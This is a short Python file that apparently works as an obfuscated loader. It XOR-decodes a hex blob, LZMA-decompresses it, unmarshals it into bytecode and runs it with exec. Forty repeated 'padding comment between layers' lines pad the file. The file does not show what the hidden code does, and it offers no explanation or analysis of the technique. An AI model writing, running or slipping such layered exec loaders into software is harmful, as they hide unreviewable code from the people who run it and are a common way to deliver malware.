from marshal import loads
import lzma
raw = bytes.fromhex("a76d2002005a5a5ebc8cee1c585a7b5b4c5a5a5a2e75bff9ba5aed5ac1075a6bda687a631fe686990fc90a5743ba867351a0daefce859c3412555d3b8aee0f0f9a2e1cde50d51c7392efce2dcc6dc94cbf58e540ab3bac9f380ff4c6ba9192a282a3784577a41f405460f3aeca24070ed3f133be1cb218460304efa67bded3e5796e857da84400f6e460455b497cacc242de9dd8295be5f8935695c26477e15c2c9df119c1290251c9b09e5a27bb7eed2c1549c30f92d406705a5a5ac5a0ce66887bc6e65a5bed5be25b5a5ab888a47aeb9e3da1585a5a5a5a5e0300")
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
# padding comment between layers
code = loads(lzma.decompress(bytes(b ^ 0x5A for b in raw)))
exec(code)
